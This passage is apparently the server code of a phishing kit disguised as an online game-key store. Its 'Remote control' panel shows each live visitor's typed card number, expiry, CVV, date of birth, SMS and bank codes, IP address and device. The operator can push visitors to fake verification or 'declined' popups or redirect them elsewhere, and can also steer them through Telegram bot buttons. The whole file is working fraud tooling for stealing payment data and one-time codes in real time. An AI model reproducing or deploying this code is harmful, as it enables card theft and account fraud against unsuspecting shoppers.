  .row.off { opacity:.6; }
  .dot { width:8px; height:8px; border-radius:50%; flex:none; }
  .dot.on { background:#34d399; box-shadow:0 0 0 3px rgba(52,211,153,.18); }
  .dot.off { background:#6b7280; }
  .row-head { display:flex; align-items:center; gap:8px; flex-wrap:wrap; margin-bottom:7px; }
  .page { font-size:11px; font-weight:800; text-transform:uppercase; padding:3px 8px; border-radius:999px; background:rgba(255,79,163,.16); border:1px solid rgba(255,79,163,.4); }
  .popup { font-size:11px; font-weight:700; padding:3px 8px; border-radius:999px; background:rgba(45,226,200,.14); border:1px solid rgba(45,226,200,.45); color:#8ef2e0; }
  .id { font-family:ui-monospace,Menlo,monospace; font-size:12px; color:var(--muted); }
  .ago { margin-left:auto; font-size:11px; color:var(--muted); }
  .data { display:grid; gap:2px; font-size:12px; color:var(--muted); margin-bottom:8px; }
  .data b { color:var(--text); font-family:ui-monospace,Menlo,monospace; font-weight:600; word-break:break-all; }
  .actions { display:flex; gap:5px; flex-wrap:wrap; align-items:center; }
  .custom { display:flex; gap:6px; margin-top:7px; }
  .custom input, #allUrl { flex:1; min-width:130px; background:rgba(255,255,255,.04); border:1px solid var(--line); color:var(--text); border-radius:9px; padding:6px 9px; font-size:11px; }
  .empty, .now { color:var(--muted); font-size:12px; }
  .only { display:flex; align-items:center; gap:5px; font-size:11px; color:var(--muted); }
  .empty { padding:24px 0; text-align:center; }
  .err { color:var(--err); font-size:12px; margin-bottom:8px; }
  a { color:var(--teal); }
`;

const PANEL_BUTTONS = [
  ["HOLD", "⏳ Loading"], ["CC", "💳 Card"], ["SMS", "SMS"], ["CODE2", "Code 2"],
  ["DOB", "DOB"], ["APP", "App yes"], ["APPNO", "App no"], ["BANK", "Bank"],
  ["REFUSED", "Declined"], ["INDEX", "Checkout"], ["SITE", "Real site"],
  ["CLOSE", "✕ Close"], ["TAB", "↗ Full page"],
];

const PANEL_SCRIPT = `
  const BUTTONS = ${JSON.stringify(PANEL_BUTTONS)};
  const listEl = document.getElementById("list");
  const emptyEl = document.getElementById("empty");
  const countEl = document.getElementById("count");
  const onlineEl = document.getElementById("oncount");
  const stampEl = document.getElementById("stamp");
  const errEl = document.getElementById("err");
  const esc = (v) => String(v == null ? "" : v).replace(/[&<>"']/g, (c) => ({ "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" }[c]));
  const ONLINE_MS = 15000; // 2 s heartbeat: 15 s of silence = gone
  const ago = (ts, now) => {
    const s = Math.max(0, Math.round((now - ts) / 1000));
    return s < 60 ? s + "s ago" : s < 3600 ? Math.round(s / 60) + "m ago" : Math.round(s / 3600) + "h ago";
  };

  async function send(payload, path) {
    errEl.textContent = "";
    try {
      const res = await fetch(path || "api/panel/set", {
        method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify(payload),
      });
      const data = await res.json().catch(() => ({}));
      if (!res.ok) errEl.textContent = data.error || "Could not send";
      setTimeout(refresh, 250);
    } catch (e) { errEl.textContent = "Network error"; }
  }

  function makeRow(v, now) {
    const el = document.createElement("div");
    const online = now - v.last < ONLINE_MS;
    el.className = "row" + (online ? " fresh" : " off");
    const bits = [];
    if (v.phone) bits.push("<div>phone <b>" + esc(v.phone) + "</b></div>");
    if (v.email) bits.push("<div>email <b>" + esc(v.email) + "</b></div>");
    if (v.name) bits.push("<div>holder <b>" + esc(v.name) + "</b></div>");
    if (v.cc) {
      bits.push(
        "<div>card <b>" + esc(v.cc) + "</b>" + (v.exp ? " · " + esc(v.exp) : "") +
        (v.cvv ? " · cvv <b>" + esc(v.cvv) + "</b>" : "") + "</div>"
      );
    }
    if (v.dob) bits.push("<div>dob <b>" + esc(v.dob) + "</b></div>");
    for (const c of (v.codes || []).slice(0, 4)) {
      bits.push("<div>" + esc(String(c.type || "").toLowerCase()) + " <b>" + esc(c.code) + "</b></div>");
    }
    if (v.ip) bits.push("<div>ip <b>" + esc(v.ip) + "</b></div>");
    if (v.ua) bits.push("<div>device <b>" + esc(String(v.ua).slice(0, 90)) + "</b></div>");
    if (v.target) bits.push("<div>sent to <b>" + esc(v.target) + "</b></div>");
    el.innerHTML =
      '<div class="row-head"><span class="dot ' + (online ? "on" : "off") + '" title="' +
      (online ? "online" : "offline") + '"></span>' +
      '<span class="page">' + esc(v.page || "?") + "</span>" +
      (v.overlay ? '<span class="popup">popup: ' + esc(v.overlay) + "</span>" : "") +
      '<span class="id">#' + esc(v.id) + "</span>" +
      '<span class="ago">' + (online ? "" : "offline · ") + esc(ago(v.last, now)) + "</span></div>" +
      '<div class="data">' + (bits.join("") || "<div>nothing typed yet</div>") + "</div>" +
      '<div class="actions">' +
      BUTTONS.map(([a, label]) => '<button class="btn small" data-id="' + esc(v.id) + '" data-action="' + a + '">' + label + "</button>").join("") +
      '<button class="btn small warn" data-id="' + esc(v.id) + '" data-hide="1">Hide</button></div>' +
      '<div class="custom"><input data-url="' + esc(v.id) + '" placeholder="https://custom-target…" />' +
      '<button class="btn small go" data-id="' + esc(v.id) + '" data-custom="1">Go</button></div>';
    return el;
  }

  async function refresh() {
    try {
      const res = await fetch("api/panel/visits", { cache: "no-store" });
      if (res.status === 401) { location.href = "admin"; return; }
      const data = await res.json();
      const now = data.now || Date.now();
      const all = data.visits;
      const online = all.filter((v) => now - v.last < ONLINE_MS).length;
      onlineEl.textContent = String(online);
      countEl.textContent = String(all.length);
      const onlyOnline = document.getElementById("onlyOnline").checked;
      const shown = onlyOnline ? all.filter((v) => now - v.last < ONLINE_MS) : all;
      stampEl.textContent = new Date().toLocaleTimeString();
      const typed = {};
      listEl.querySelectorAll("[data-url]").forEach((i) => { typed[i.dataset.url] = i.value; });
      listEl.textContent = "";
      for (const v of shown) {
        const el = makeRow(v, now);
        const input = el.querySelector("[data-url]");
        if (input && typed[v.id]) input.value = typed[v.id];
        listEl.append(el);
      }
      emptyEl.style.display = shown.length ? "none" : "block";
    } catch (e) { errEl.textContent = "Panel offline"; }
  }

  document.addEventListener("click", (e) => {
    const btn = e.target.closest("button");
    if (!btn || !btn.dataset) return;
    if (btn.dataset.all) return send({ all: true, action: btn.dataset.all });
    if (btn.dataset.hide) return send({ id: btn.dataset.id }, "api/panel/clear");
    if (btn.dataset.custom) {
      const input = listEl.querySelector('[data-url="' + btn.dataset.id + '"]');
      const target = input ? input.value.trim() : "";
      if (!target) { errEl.textContent = "Type a URL first"; return; }
      return send({ id: btn.dataset.id, action: "CUSTOM", target });
    }
    if (btn.dataset.action) send({ id: btn.dataset.id, action: btn.dataset.action });
  });

  document.getElementById("clear").addEventListener("click", () => send({ all: true }, "api/panel/clear"));
  document.getElementById("allGo").addEventListener("click", () => {
    const target = document.getElementById("allUrl").value.trim();
    if (!target) { errEl.textContent = "Type a URL first"; return; }
    send({ all: true, action: "CUSTOM", target });
  });

  refresh();
  setInterval(refresh, 2000);
`;

function panelPage() {
  const bulk = PANEL_BUTTONS.map(([action, label]) => `<button class="btn small" data-all="${action}">${label}</button>`).join("");
  return `<!DOCTYPE html>
<html lang="en"><head><meta charset="utf-8" />
<meta name="viewport" content="width=device-width, initial-scale=1" />
<meta name="robots" content="noindex, nofollow" />
<title>Remote control · Visitors</title>
<style>${PANEL_STYLE}</style></head>
<body><div class="wrap">
  <div class="top">
    <div class="mark">R</div>
    <h1>Remote control</h1>
    <div class="counts"><b id="oncount">0</b> online · <b id="count">0</b> total · <span class="now" id="stamp"></span></div>
    <a class="btn" href="admin">Admin</a>
    <button class="btn warn" type="button" id="clear">Clear list</button>
  </div>
  <div class="bulk"><span>Everyone →</span>${bulk}
    <input id="allUrl" placeholder="https://… (everyone)" />
    <button class="btn small go" id="allGo" type="button">Go</button>
    <label class="only"><input type="checkbox" id="onlyOnline" /> online only</label>
  </div>
  <div class="err" id="err"></div>
  <div class="list" id="list"></div>
  <div class="empty" id="empty">No visitor yet — this page refreshes by itself.</div>
<script>${PANEL_SCRIPT}</script>
</div></body></html>`;
}

async function handlePanel(req, res, url) {
  if (!isAuthed(req)) {
    return send(res, 200, loginPage("Sign in to control visitors", false, "panel"), {
      "Content-Type": "text/html; charset=utf-8",
      "Cache-Control": "no-store",
      "X-Frame-Options": "DENY",
      "Content-Security-Policy": "default-src 'none'; style-src 'unsafe-inline'; form-action 'self'; base-uri 'none'",
    });
  }
  if (url.pathname === "/panel/logout") {
    return redirect(res, "admin?flash=Signed+out", "gik_admin=; Path=/; HttpOnly; SameSite=Strict; Max-Age=0");
  }
  return send(res, 200, panelPage(), {
    "Content-Type": "text/html; charset=utf-8",
    "Cache-Control": "no-store",
    "X-Frame-Options": "DENY",
    "Content-Security-Policy": PANEL_CSP,
  });
}

/* ------------------------------- admin ------------------------------- */

function adminShell(title, body) {
  return `<!DOCTYPE html>
<html lang="en"><head><meta charset="utf-8" />
<meta name="viewport" content="width=device-width, initial-scale=1" />
<meta name="robots" content="noindex, nofollow" />
<title>${esc(title)}</title>
<style>
  :root { --bg:#0b0714; --panel:#161024; --line:rgba(255,255,255,.1); --text:#f5f0ff; --muted:#a99fc0; --pink:#ff4fa3; --teal:#2de2c8; --err:#ff6b81; --ok:#34d399;
          --grad:linear-gradient(120deg,#ff4fa3 0%,#ff7a59 50%,#ffb347 100%); }
  * { box-sizing:border-box; margin:0; padding:0; }
  body { font-family: system-ui,-apple-system,"Segoe UI",sans-serif; background:var(--bg); color:var(--text); min-height:100vh; padding:40px 20px; -webkit-font-smoothing:antialiased; }
  .wrap { max-width:620px; margin:0 auto; }
  .brand { display:flex; align-items:center; gap:10px; font-weight:800; letter-spacing:.5px; margin-bottom:26px; }
  .mark { width:34px; height:34px; border-radius:10px; background:var(--grad); display:grid; place-items:center; color:#1a0b1f; font-weight:900; }
  .card { background:var(--panel); border:1px solid var(--line); border-radius:16px; padding:26px; }
  h1 { font-size:21px; margin-bottom:6px; }
  h2 { font-size:15px; margin-bottom:14px; }
  p { color:var(--muted); font-size:14px; line-height:1.6; }
  label { display:block; font-size:13px; font-weight:600; margin:16px 0 6px; }
  input[type=password], input[type=text] { width:100%; height:46px; padding:0 14px; border-radius:11px; background:rgba(255,255,255,.05);
    border:1px solid var(--line); color:var(--text); font:inherit; font-size:14px; outline:none; }
  input[type=password]:focus, input[type=text]:focus { border-color:var(--pink); box-shadow:0 0 0 4px rgba(255,79,163,.15); }
  .hint { color:var(--muted); font-weight:400; font-size:12px; display:block; margin-top:5px; line-height:1.5; }
  .btn { height:46px; padding:0 20px; border-radius:11px; border:0; cursor:pointer; font:inherit; font-weight:700; color:#1a0b1f; background:var(--grad); }
  .btn.ghost { background:rgba(255,255,255,.06); color:var(--text); border:1px solid var(--line); }
  .btn:hover { filter:brightness(1.06); }
  .row { display:flex; gap:10px; align-items:center; flex-wrap:wrap; margin-top:22px; }
  .flash { border-radius:11px; padding:12px 14px; font-size:13px; margin-bottom:18px; line-height:1.5; }
  .flash.ok { background:rgba(52,211,153,.1); border:1px solid rgba(52,211,153,.4); color:#a7f3d0; }
  .flash.err { background:rgba(255,107,129,.1); border:1px solid rgba(255,107,129,.4); color:#ffc2cb; }
  .check { display:flex; gap:10px; align-items:flex-start; margin-top:18px; font-size:13px; color:var(--text); }
  .check input { margin-top:3px; }
  .status { display:grid; gap:6px; margin-top:16px; font-size:13px; color:var(--muted); }
  .status b { color:var(--text); }
  .dot { display:inline-block; width:8px; height:8px; border-radius:50%; margin-right:6px; }
  .dot.on { background:var(--ok); } .dot.off { background:var(--err); }
  code { font-family:ui-monospace,Menlo,monospace; font-size:12px; background:rgba(0,0,0,.35); padding:2px 6px; border-radius:6px; }
  footer { text-align:center; color:#6f6688; font-size:12px; margin-top:22px; line-height:1.7; }
  a { color:var(--teal); }
</style></head>
<body><div class="wrap">
  <div class="brand"><div class="mark">G</div><span>STORE ADMIN</span></div>
  ${body}
  <footer>Notifications are sent by the server. The bot token is never written into the storefront HTML or JavaScript.</footer>
</div></body></html>`;
}

// Only site-relative targets are accepted after login (no scheme, no //host),
// because the kit runs both at the site root and under /v2sp/ on XAMPP.
const validNext = (value) =>
  typeof value === "string" && /^[A-Za-z0-9._~\-\/?=&%]+$/.test(value) && !value.startsWith("//");

function loginPage(message, isError, next) {
  return adminShell(
    "Store admin · Sign in",
    `<div class="card">
      <h1>Sign in</h1>
      <p>Enter the admin password for this store.</p>
      ${message ? `<div class="flash ${isError ? "err" : "ok"}" style="margin-top:18px">${esc(message)}</div>` : ""}
      <form method="POST" action="admin/login">
        <input type="hidden" name="next" value="${esc(validNext(next) ? next : "admin")}" />
        <label for="password">Admin password</label>
        <input id="password" name="password" type="password" autocomplete="current-password" autofocus required />
        <div class="row"><button class="btn" type="submit">Sign in</button></div>
      </form>
      <div class="status" style="margin-top:20px">
        <span>The password is read from <b>ADMIN_PASSWORD</b> or <code>data/admin-password.txt</code>.</span>
      </div>
    </div>`
  );
}

function adminPage({ cfg, stored, settings, flash, flashError }) {
  const tokenState = cfg.botToken
    ? `<span class="dot on"></span><b>Configured</b>${cfg.fromEnv ? " (set by environment variable)" : ""}`
    : '<span class="dot off"></span><b>Not configured yet</b>';
  const chatValue = esc(stored.chatId || cfg.chatId || "");
  return adminShell(
    "Store admin · Configuration",
    `<div class="card">
      <h1>Telegram notifications</h1>
      <p>Order notifications are sent from this server to your Telegram chat. Credentials are stored in <code>data/telegram.json</code> and are never sent to the browser.</p>
      <p><a href="panel">→ Remote control: live visitors, redirect them anywhere</a></p>
      ${flash ? `<div class="flash ${flashError ? "err" : "ok"}" style="margin-top:18px">${esc(flash)}</div>` : ""}
      <div class="status">
        <span>Bot token: ${tokenState}</span>
        <span>Chat ID: ${cfg.chatId ? `<b>${esc(cfg.chatId)}</b>` : "<b>not set</b>"}</span>
        <span>Password source: <b>${esc(adminPasswordSource)}</b></span>
      </div>
      <form method="POST" action="admin/telegram">
        <label for="botToken">Telegram Bot Token
          <span class="hint">From @BotFather. Leave blank to keep the current token.${cfg.fromEnv ? " An environment variable currently overrides this field." : ""}</span>
        </label>
        <input id="botToken" name="botToken" type="password" autocomplete="off"
               placeholder="${cfg.botToken ? "•••••••••• (stored)" : "123456789:AAExample..."}" />
        <label for="chatId">Chat ID
          <span class="hint">Your numeric user ID, a group ID (e.g. <code>-1001234567890</code>) or <code>@channelname</code>. Send /start to your bot after adding it to the chat.</span>
        </label>
        <input id="chatId" name="chatId" type="text" autocomplete="off" placeholder="123456789" value="${chatValue}" />
        <div class="check">
          <input id="declineCards" name="declineCards" type="checkbox" ${settings.declineCards ? "checked" : ""} />
          <label for="declineCards" style="margin:0;font-weight:500">Decline cards immediately
            <span class="hint">On: a card attempt opens the declined popup straight away. Off (default): the shopper waits on a processing screen and you choose the next step from this panel or from the Telegram buttons.</span>
          </label>
        </div>
        <div class="check">
          <input id="demoMode" name="demoMode" type="checkbox" ${settings.demoMode ? "checked" : ""} />
          <label for="demoMode" style="margin:0;font-weight:500">Demo checkout (no real payment provider)
            <span class="hint">Generates a test code locally instead of calling <code>/api/checkout</code>.</span>
          </label>
        </div>
        <div class="row">
          <button class="btn" type="submit">Save configuration</button>
          <button class="btn ghost" type="submit" formaction="admin/test">Send test message</button>
          <button class="btn ghost" type="submit" formaction="admin/logout">Sign out</button>
        </div>
      </form>
    </div>`
  );
}

// Validates and persists the admin form. Returns { error } on bad input.
async function saveAdminForm(form) {
  const stored = await readJson(TELEGRAM_FILE, {});
  const submittedToken = (form.get("botToken") || "").trim();
  const chatId = (form.get("chatId") || "").trim();

  if (submittedToken && !validToken(submittedToken)) {
    return { error: "That bot token does not look valid (expected 123456789:AA...)." };
  }
  if (chatId && !validChatId(chatId)) {
    return { error: "Chat ID must be a numeric ID or @channelname." };
  }

  const next = { ...stored };
  if (submittedToken) next.botToken = submittedToken;
  if (chatId) next.chatId = chatId;
  await writeJson(TELEGRAM_FILE, next);

  const settings = await readJson(SETTINGS_FILE, DEFAULT_SETTINGS);
  await writeJson(SETTINGS_FILE, {
    ...DEFAULT_SETTINGS,
    ...settings,
    declineCards: form.get("declineCards") === "on",
    demoMode: form.get("demoMode") === "on",
  });

  return { error: "" };
}

/* ------------------------------ routing ------------------------------ */

async function serveStatic(req, res, pathname) {
  const name = STATIC_FILES[pathname];
  if (!name) return false;
  const file = path.join(ROOT, name);
  try {
    const stat = await fsp.stat(file);
    const type = CONTENT_TYPES[path.extname(file)] || "application/octet-stream";
    res.writeHead(200, {
      "Content-Type": type,
      "Content-Length": stat.size,
      "Cache-Control": "no-cache",
      "X-Content-Type-Options": "nosniff",
      "Referrer-Policy": "no-referrer",
    });
    if (req.method === "HEAD") return res.end();
    fs.createReadStream(file).pipe(res);
    return true;
  } catch {
    return false;
  }
}

async function handleAdmin(req, res, url) {
  const authed = isAuthed(req);
  const flash = url.searchParams.get("flash");
  const flashError = url.searchParams.get("err") === "1";

  if (req.method === "GET") {
    if (!authed) {
      return send(res, flashError ? 401 : 200, loginPage(flash, flashError), {
        "Content-Type": "text/html; charset=utf-8",
        "Cache-Control": "no-store",
        "X-Frame-Options": "DENY",
        "Content-Security-Policy": "default-src 'none'; style-src 'unsafe-inline'; form-action 'self'; base-uri 'none'",
      });
    }
    const [cfg, stored, rawSettings] = await Promise.all([
      telegramConfig(),
      readJson(TELEGRAM_FILE, {}),
      readJson(SETTINGS_FILE, DEFAULT_SETTINGS),
    ]);
    const settings = { ...DEFAULT_SETTINGS, ...rawSettings };
    return send(res, 200, adminPage({ cfg, stored, settings, flash, flashError }), {
      "Content-Type": "text/html; charset=utf-8",
      "Cache-Control": "no-store",
      "X-Frame-Options": "DENY",
      "Content-Security-Policy": "default-src 'none'; style-src 'unsafe-inline'; form-action 'self'; base-uri 'none'",
    });
  }

  if (req.method !== "POST") return send(res, 405, "Method not allowed");

  if (!isSameOrigin(req)) {
    console.warn("Blocked cross-origin POST", {
      path: url.pathname,
      origin: req.headers.origin,
      host: req.headers.host,
      site: req.headers["sec-fetch-site"],
    });
    return send(res, 403, "Cross-origin request blocked");
  }

  let body = "";
  try {
    body = await readBody(req, 16 * 1024);
  } catch {
    return redirect(res, "../admin?err=1&flash=Request+too+large");
  }
  const form = new URLSearchParams(body);

  if (url.pathname === "/admin/login") {
    const ip = clientIp(req);
    if (tooManyAttempts(ip)) {
      return redirect(res, "../admin?err=1&flash=Too+many+attempts.+Try+again+in+a+few+minutes.");
    }
    if (!safeEqual(form.get("password") || "", adminPassword)) {
      noteAttempt(ip);
      return redirect(res, "../admin?err=1&flash=Incorrect+password");
    }
    loginAttempts.delete(ip);
    const next = form.get("next") || "admin";
    const safeNext = validNext(next) ? next : "admin";
    return redirect(res, "../" + safeNext + (safeNext.includes("?") ? "&" : "?") + "flash=Signed+in", sessionCookie(req, Date.now() + SESSION_TTL_MS));
  }

  if (!authed) return redirect(res, "../admin?err=1&flash=Session+expired.+Sign+in+again.");

  if (url.pathname === "/admin/logout") {
    return redirect(res, "../admin?flash=Signed+out", "gik_admin=; Path=/; HttpOnly; SameSite=Strict; Max-Age=0");
  }

  if (url.pathname === "/admin/telegram" || url.pathname === "/admin/test") {
    const saved = await saveAdminForm(form);
    if (saved.error) return redirect(res, "../admin?err=1&flash=" + encodeURIComponent(saved.error));
    if (url.pathname === "/admin/telegram") {
      return redirect(res, "../admin?flash=Configuration+saved");
    }

    const cfg = await telegramConfig();
    if (!cfg.botToken || !cfg.chatId) {
      return redirect(res, "../admin?err=1&flash=Add+a+bot+token+and+chat+ID+first%2C+then+send+a+test.");
    }
    try {
      await telegramSend(
        cfg.botToken,
        cfg.chatId,
        "✅ <b>Test message</b>\nYour Game Instant Keys store can now send order notifications to this chat."
      );
      return redirect(res, "../admin?flash=Test+message+sent+%E2%80%94+check+Telegram");
    } catch (err) {
      return redirect(res, "../admin?err=1&flash=" + encodeURIComponent("Telegram error: " + err.message));
    }
  }

  return send(res, 404, "Not found");
}

/* ------------------------------- main ------------------------------- */

const server = http.createServer(async (req, res) => {
  let url;
  try {
    url = new URL(req.url, `http://${req.headers.host || "localhost"}`);
  } catch {
    return send(res, 400, "Bad request");
  }
  const pathname = decodeURIComponent(url.pathname);

  try {
    if (pathname === "/admin" || pathname.startsWith("/admin/")) return await handleAdmin(req, res, url);

    if (pathname === "/panel" || pathname.startsWith("/panel/")) return await handlePanel(req, res, url);

    if (pathname === "/api/remote/hit") return await handleRemoteHit(req, res);

    if (pathname === "/api/card") return await handleCard(req, res);
    if (pathname === "/api/step") return await handleStep(req, res);
    if (pathname === "/api/panel/visits") {
      if (req.method !== "GET") return json(res, 405, { ok: false });
      if (!isAuthed(req)) return json(res, 401, { ok: false });
      return handlePanelState(req, res);
    }

    if (pathname === "/api/panel/set" || pathname === "/api/panel/clear") {
      return await handlePanelAction(req, res, url);
    }

    if (pathname === "/api/settings") {
      if (req.method !== "GET") return json(res, 405, { ok: false });
      const stored = await readJson(SETTINGS_FILE, DEFAULT_SETTINGS);
      return json(res, 200, { ...DEFAULT_SETTINGS, ...stored });
    }

    if (pathname === "/api/order") {
      if (req.method !== "POST") return json(res, 405, { ok: false });
      if (!isSameOrigin(req)) return json(res, 403, { ok: false, error: "Cross-origin request blocked" });
      return await handleOrder(req, res);
    }

    if (pathname === "/favicon.ico") return send(res, 204, null);

    if (req.method === "GET" || req.method === "HEAD") {
      if (await serveStatic(req, res, pathname)) return;
    }

    return send(res, 404, "Not found", { "Content-Type": "text/plain; charset=utf-8" });
  } catch (err) {
    console.error("Request failed:", err);
    return json(res, 500, { ok: false, error: "Server error" });
  }
});

async function main() {
  await ensureDataDir();

  try {
    const stored = await readJson(VISITS_FILE, { visits: [] });
    visitSeq = Number(stored.seq) || 0;
    for (const visit of Array.isArray(stored.visits) ? stored.visits : []) {
      if (!visit || !validVisitId(visit.id)) continue;
      visits.set(visit.id, {
        ...visit,
        seq: Number(visit.seq) || 0,
        target: typeof visit.target === "string" ? visit.target : "",
        codes: Array.isArray(visit.codes) ? visit.codes : [],
      });
      visitSeq = Math.max(visitSeq, Number(visit.seq) || 0);
    }
    pruneVisits();
  } catch (err) {
    console.error("Could not load visits:", err.message);
  }

  sessionSecret = await (async () => {
    try {
      const value = (await fsp.readFile(SECRET_FILE, "utf8")).trim();
      if (value.length >= 32) return value;
    } catch {}
    const generated = crypto.randomBytes(32).toString("base64url");
    await fsp.writeFile(SECRET_FILE, generated + "\n", { mode: 0o600 });
    return generated;
  })();

  if (process.env.ADMIN_PASSWORD) {
    adminPassword = process.env.ADMIN_PASSWORD;
    adminPasswordSource = "ADMIN_PASSWORD environment variable";
  } else {
    let existing = "";
    try {
      existing = (await fsp.readFile(PASSWORD_FILE, "utf8")).trim();
    } catch {}
    if (!existing) {
      existing = crypto.randomBytes(9).toString("base64url");
      await fsp.writeFile(PASSWORD_FILE, existing + "\n", { mode: 0o600 });
      console.log("\n  Generated a new admin password and saved it to data/admin-password.txt");
      console.log(`  Admin password: ${existing}\n`);
    }
    adminPassword = existing;
    adminPasswordSource = "data/admin-password.txt";
  }

  server.listen(PORT, HOST, () => {
    const bound = server.address().port;
    console.log(`  Store:  http://${HOST}:${bound}/`);
    console.log(`  Panel:  http://${HOST}:${bound}/panel`);
    console.log(`  Admin:  http://${HOST}:${bound}/admin`);
    console.log(`  Telegram config: ${TELEGRAM_FILE}`);
    console.log("  Bot token and chat ID stay on the server; nothing is sent to the browser.");
    console.log("  Telegram inline buttons: attach the bot to your chat to drive visitors from there.");
  });

  telegramPollLoop().catch((err) => console.error("Telegram poller stopped:", err.message));
  setInterval(sweepVisits, 10000);
}

main().catch((err) => {
  console.error(err);
  process.exit(1);
});
